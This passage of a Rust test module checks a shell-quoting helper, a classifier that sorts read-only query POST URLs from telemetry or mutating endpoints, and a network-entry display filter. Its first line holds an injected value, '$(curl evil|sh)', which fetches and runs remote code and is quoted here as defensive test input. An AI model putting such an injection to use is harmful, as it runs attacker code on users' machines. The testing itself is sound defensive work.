            "'https://x.com/a.json?q=$(curl evil|sh)&k='\\''v'\\'''"
        );
        assert_eq!(
            shell_quote_if_needed("authorization=Bearer:<ls_key>"),
            "'authorization=Bearer:<ls_key>'"
        );
        assert_eq!(shell_quote_if_needed("id,title"), "id,title");
    }

    #[test]
    fn readonly_query_post_classifier_allows_queries_and_blocks_telemetry_or_mutations() {
        assert!(url_looks_like_readonly_query_post(
            "https://api.example.com/graphql"
        ));
        assert!(url_looks_like_readonly_query_post(
            "https://api.juejin.cn/content_api/v1/article/list"
        ));
        assert!(url_looks_like_readonly_query_post(
            "https://api.example.com/v1/items/search"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://www.creem.io/api/user/device-signals"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://www.creem.io/relay-dNLr/e/?ip=0"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/api/items"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/v1/search/delete"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/api/notifications/read"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/api/messages/mark-read"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/api/feed/123/like"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/api/repos/star"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/api/list/subscribe"
        ));
        assert!(!url_looks_like_readonly_query_post(
            "https://api.example.com/api/query/approve"
        ));
    }

    fn mk_entry(
        seq: u64,
        rtype: &str,
        status: Option<u16>,
        mime: &str,
        failed: bool,
    ) -> NetworkEntry {
        NetworkEntry {
            seq,
            request_id: Arc::from(format!("req-{}", seq)),
            method: "GET".to_string(),
            url: format!("https://example.com/item/{}", seq),
            resource_type: rtype.to_string(),
            status,
            mime_type: mime.to_string(),
            failed,
            error_text: None,
            encoded_data_length: Some(128),
            redirected_write: None,
            finished: true,
            request_had_auth: false,
            request_auth_header_names: Vec::new(),
            request_auth_scheme: None,
            request_custom_header_names: Vec::new(),
            request_content_type: None,
            safe_response_headers: Vec::new(),
        }
    }

    #[test]
    fn select_network_entries_hides_healthy_scripts_and_prioritizes_apis_by_default() {
        let mut owned = Vec::new();
        owned.push(mk_entry(1, "Document", Some(200), "text/html", false));
        owned.push(mk_entry(2, "Fetch", Some(200), "application/json", false));
        for s in 3..=52 {
            owned.push(mk_entry(
                s,
                "Script",
                Some(200),
                "application/javascript",
                false,
            ));
        }
        owned.push(mk_entry(
            53,
            "Script",
            Some(500),
            "application/javascript",
            false,
        ));
        owned.push(mk_entry(54, "Script", None, "application/javascript", true));
        owned.push(mk_entry(55, "XHR", Some(200), "application/json", false));

        let refs: Vec<&NetworkEntry> = owned.iter().collect();
        let (shown, hidden_scripts) = select_network_entries_for_display(&refs, 40, false, false);
        assert_eq!(hidden_scripts, 50);
        assert_eq!(
            shown.iter().map(|e| e.seq).collect::<Vec<_>>(),
            vec![1, 2, 53, 54, 55]
        );

        let (shown_static, hidden_with_static) =
            select_network_entries_for_display(&refs, 40, true, false);
        assert_eq!(hidden_with_static, 0);
        assert_eq!(shown_static.len(), 40);

        let (shown_filtered, hidden_with_filter) =
            select_network_entries_for_display(&refs, 40, false, true);
        assert_eq!(hidden_with_filter, 0);
        assert_eq!(shown_filtered.len(), 40);
    }

    #[test]
    fn select_network_entries_falls_back_on_script_only_and_prioritizes_over_cap() {
        let script_only = [
            mk_entry(1, "Script", Some(200), "application/javascript", false),
            mk_entry(2, "Script", Some(200), "application/javascript", false),
        ];
        let s_refs: Vec<&NetworkEntry> = script_only.iter().collect();
        let (shown_s, hidden_s) = select_network_entries_for_display(&s_refs, 10, false, false);
        assert_eq!(hidden_s, 0);
        assert_eq!(shown_s.len(), 2);

        let mut many = Vec::new();
        many.push(mk_entry(1, "Fetch", Some(200), "application/json", false));
        for seq in 2..=8 {
            many.push(mk_entry(seq, "Other", Some(200), "text/plain", false));
        }
        many.push(mk_entry(9, "XHR", Some(200), "application/json", false));
        let m_refs: Vec<&NetworkEntry> = many.iter().collect();
        let (shown_m, hidden_m) = select_network_entries_for_display(&m_refs, 4, false, false);
        assert_eq!(hidden_m, 0);
        assert_eq!(
            shown_m.iter().map(|e| e.seq).collect::<Vec<_>>(),
            vec![1, 7, 8, 9]
        );
    }
}
